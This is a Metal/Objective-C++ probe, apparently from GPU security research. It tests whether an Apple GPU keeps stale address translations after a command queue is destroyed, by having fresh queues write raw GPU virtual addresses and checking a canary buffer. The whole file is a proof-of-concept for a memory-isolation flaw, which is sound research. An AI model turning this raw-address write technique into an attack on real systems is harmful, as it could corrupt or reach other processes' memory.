// UATContextRebindProbe.mm
// Candidate B oracle: context ID (ASID=ctx) removal (ep11) on queue/context A followed by
// re-binding a new context on queue B (ep10). If ep11's CPU 'tlbi aside1osnxs' + dsb did not
// wait for GMMU TLB completion (T8150 ep11 issues no private GMMU invalidate instructions),
// a raw GPU store on queue B to V_A may hit stale (ASID=ctx, V_A) -> P_A entries.
//
// Oracle design (pure public Metal, non-crash):
//   - bufA (Shared) is KEPT ALIVE and CPU-readable, so P_A stays pinned and directly observable.
//   - Queue A maps bufA (useResource) and warms TLB via raw-address store to V_A; verify CPU sees warmVal.
//   - Destroy queue A (inner autoreleasepool drain, verify weak ref dealloc -> drives context release path).
//   - Create fresh queue B (likely reuses allocator's freed ctx slot via ep10) and raw-store magic to V_A
//     WITHOUT binding bufA.
//   - If bufA receives magic, self-verify with a sacrificial fresh queue C (never bound bufA):
//     if queue C can ALSO write bufA via V_A, then V_A is still legitimately mapped for fresh contexts
//     (ambiguous shared mapping, NOT proof of stale TLB). Only if queue C cannot reach bufA do we count
//     an unambiguous staleCtxHit.

#import "UATContextRebindProbe.h"
#include <unistd.h>
#include <vector>

static NSString* const kRebindShader = @R"MSL(
#include <metal_stdlib>
using namespace metal;

kernel void rebind_store(const device uint64_t* addrs [[buffer(0)]],
                         constant uint64_t& baseValue [[buffer(1)]],
                         constant uint32_t& count [[buffer(2)]],
                         uint tid [[thread_position_in_grid]]) {
    if (tid >= count) return;
    uint64_t a = addrs[tid];
    if ((a & 7ull) != 0) return;
    device uint64_t* p = (device uint64_t*)(uintptr_t)a;
    *p = baseValue + (uint64_t)tid;
}
)MSL";

namespace {
constexpr uint64_t kPageSize = 0x4000ULL;

struct RebindCtx {
    id<MTLDevice> dev = nil;
    id<MTLComputePipelineState> pso = nil;
    id<MTLBuffer> addrBuf = nil;
    uint32_t capPages = 0;
};

static bool EnsureRebind(RebindCtx& ctx, uint32_t pages) {
    if (ctx.dev && ctx.capPages >= pages && ctx.pso) return true;
    NSError* err = nil;
    id<MTLLibrary> lib = [ctx.dev newLibraryWithSource:kRebindShader options:nil error:&err];
    if (!lib) { NSLog(@"[UATRebind] lib err: %@", err); return false; }
    id<MTLComputePipelineState> pso = [ctx.dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"rebind_store"] error:&err];
    if (!pso) { NSLog(@"[UATRebind] pso err: %@", err); return false; }
    id<MTLBuffer> ab = [ctx.dev newBufferWithLength:(std::max(pages, 64u) * 8) options:MTLResourceStorageModeShared];
    if (!ab) return false;
    ctx.pso = pso;
    ctx.addrBuf = ab;
    ctx.capPages = std::max(pages, 64u);
    return true;
}

// 1 = completed OK, 0 = Metal error, -1 = timeout
static int RunRebindStore(RebindCtx& ctx, id<MTLCommandQueue> q, const std::vector<uint64_t>& vas,
                          uint64_t baseVal, uint32_t timeoutMs, id<MTLBuffer> warmBind) {
    uint32_t count = (uint32_t)vas.size();
    memcpy(ctx.addrBuf.contents, vas.data(), count * sizeof(uint64_t));
    id<MTLCommandBuffer> cb = [q commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
    if (!cb || !enc) return 0;
    [enc setComputePipelineState:ctx.pso];
    [enc setBuffer:ctx.addrBuf offset:0 atIndex:0];
    [enc setBytes:&baseVal length:sizeof(baseVal) atIndex:1];
    [enc setBytes:&count length:sizeof(count) atIndex:2];
    if (warmBind) {
        [enc useResource:warmBind usage:MTLResourceUsageWrite];
    }
    [enc dispatchThreads:MTLSizeMake(count, 1, 1)
      threadsPerThreadgroup:MTLSizeMake(std::min(count, 64u), 1, 1)];
    [enc endEncoding];

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [cb addCompletedHandler:^(id<MTLCommandBuffer> /*b*/) { dispatch_semaphore_signal(sem); }];
    [cb commit];
    long w = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)std::max(timeoutMs, 1u) * 1000000LL));
    if (w != 0) return -1;
    return (cb.status == MTLCommandBufferStatusCompleted) ? 1 : 0;
}

static bool BufHasBase(id<MTLBuffer> b, uint64_t baseVal, uint32_t pageCount) {
    volatile uint64_t* c = (volatile uint64_t*)b.contents;
    const uint32_t stride = (uint32_t)(kPageSize / 8);
    for (uint32_t i = 0; i < pageCount; ++i) {
        if (c[i * stride] != (baseVal + i)) return false;
    }
    return true;
}

static void SetBufBase(id<MTLBuffer> b, uint64_t baseVal, uint32_t pageCount) {
    volatile uint64_t* c = (volatile uint64_t*)b.contents;
    const uint32_t stride = (uint32_t)(kPageSize / 8);
    for (uint32_t i = 0; i < pageCount; ++i) c[i * stride] = baseVal + i;
}

} // namespace

extern "C" UATCtxRebindConfig UATMakeDefaultCtxRebindConfig(void) {
    UATCtxRebindConfig c{};
    c.trials = 200;
    c.bufBytes = 65536;
    c.timeoutMs = 200;
    c.interQueueDelayUs = 0;
    return c;
}

extern "C" UATCtxRebindResult UATRunContextRebindProbe(UATCtxRebindConfig cfg) {
    UATCtxRebindResult res{};
    res.firstStaleTrial = UINT64_MAX;
    res.firstStaleVA = 0;

    if (cfg.bufBytes < kPageSize || (cfg.bufBytes % kPageSize) != 0) cfg.bufBytes = 65536;
    if (cfg.timeoutMs == 0) cfg.timeoutMs = 200;
    const uint32_t pageCount = cfg.bufBytes / (uint32_t)kPageSize;

    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) return res;
    RebindCtx rctx{};
    rctx.dev = dev;
    if (!EnsureRebind(rctx, pageCount)) return res;

    const double t0 = [NSDate timeIntervalSinceReferenceDate];
    uint32_t nTrials = std::min(cfg.trials, 0xFFFFu);

    for (uint32_t trial = 0; trial < nTrials; ++trial) {
        @autoreleasepool {
            res.trialsRun++;

            // Allocate bufA and keep it alive for the entire trial (pins P_A).
            id<MTLBuffer> bufA = [dev newBufferWithLength:cfg.bufBytes options:MTLResourceStorageModeShared];
            if (!bufA) continue;
            uint64_t vaA = bufA.gpuAddress;
            std::vector<uint64_t> vas(pageCount);
            for (uint32_t i = 0; i < pageCount; ++i) vas[i] = vaA + i * kPageSize;

            // 1. Create queue A in inner pool, warm TLB on it, then destroy queue A.
            __weak id<MTLCommandQueue> weakQA = nil;
            bool warmOK = false;
            const uint64_t warmVal = 0x7A11000000000000ULL | ((uint64_t)(trial & 0xFFFF) << 16);
            {
                @autoreleasepool {
                    id<MTLCommandQueue> qA = [dev newCommandQueue];
                    weakQA = qA;
                    if (qA) {
                        warmOK = (RunRebindStore(rctx, qA, vas, warmVal, cfg.timeoutMs, bufA) == 1);
                        if (warmOK && !BufHasBase(bufA, warmVal, pageCount)) warmOK = false;
                        // Drain qA's in-flight work before teardown so ep11 isn't racing in-flight CB retention.
                        if (warmOK) {
                            id<MTLCommandBuffer> syncCB = [qA commandBuffer];
                            [syncCB commit];
                            [syncCB waitUntilCompleted];
                        }
                    }
                    qA = nil;
                }
            }
            if (!warmOK) {
                res.warmFailed++;
                continue;
            }
            res.warmSuccess++;
            if (weakQA != nil) res.queueAReleaseDeferred++;

            // 2. Set known canary in bufA before probing from fresh queue B.
            const uint64_t canaryBase = 0xC33C000000000000ULL | ((uint64_t)(trial & 0xFFFF) << 16);
            SetBufBase(bufA, canaryBase, pageCount);

            if (cfg.interQueueDelayUs) usleep(cfg.interQueueDelayUs);

            // 3. Create fresh queue B (ep10 set ctx) and raw-store magic to old VA_A without binding bufA.
            id<MTLCommandQueue> qB = [dev newCommandQueue];
            const uint64_t magicB = 0x57B2000000000000ULL | ((uint64_t)(trial & 0xFFFF) << 16);
            int stB = qB ? RunRebindStore(rctx, qB, vas, magicB, cfg.timeoutMs, nil) : -1;
            if (stB < 0) {
                res.probeTimeouts++;
            } else if (stB == 0) {
                res.probeFaults++;
            } else {
                res.probeCompleted++;
            }

            // 4. Self-verify any hit on bufA with a sacrificial fresh queue C (never bound bufA).
            bool bHitBufA = (stB == 1) && BufHasBase(bufA, magicB, pageCount);
            if (bHitBufA) {
                SetBufBase(bufA, canaryBase, pageCount); // restore clean canary
                id<MTLCommandQueue> qC = [dev newCommandQueue];
                const uint64_t ctrlVal = 0xC07C000000000000ULL | ((uint64_t)(trial & 0xFFFF) << 16);
                int stC = qC ? RunRebindStore(rctx, qC, vas, ctrlVal, cfg.timeoutMs, nil) : -1;
                bool cAlsoWrote = (stC == 1) && BufHasBase(bufA, ctrlVal, pageCount);
                if (cAlsoWrote) {
                    res.controlWroteBufA++; // V_A is still legitimately mapped/reachable -> ambiguous, not stale TLB proof
                } else {
                    res.staleCtxHits++; // queue B reached P_A while fresh queue C could not!
                    res.trialsWithStaleHit++;
                    if (res.firstStaleTrial == UINT64_MAX) {
                        res.firstStaleTrial = trial;
                        res.firstStaleVA = vaA;
                    }
                }
            }
            qB = nil;
        }
    }

    res.elapsedMs = ([NSDate timeIntervalSinceReferenceDate] - t0) * 1000.0;
    return res;
}

extern "C" NSString* UATFormatCtxRebindResult(const UATCtxRebindResult& r) {
    return [NSString stringWithFormat:
        @"trials=%u warmOK=%u warmFail=%u qRelDefer=%u | probeOK=%u fault=%u timeout=%u | "
         "STALE_CTX_HITS=%u (trials=%u) | controlAlsoWrote=%u | first=(trial:%@ va:%@) | %.1f ms",
        r.trialsRun, r.warmSuccess, r.warmFailed, r.queueAReleaseDeferred,
        r.probeCompleted, r.probeFaults, r.probeTimeouts,
        r.staleCtxHits, r.trialsWithStaleHit, r.controlWroteBufA,
        r.firstStaleTrial == UINT64_MAX ? @"none" : @(r.firstStaleTrial),
        r.firstStaleTrial == UINT64_MAX ? @"-" : [NSString stringWithFormat:@"0x%llx", r.firstStaleVA],
        r.elapsedMs];
}
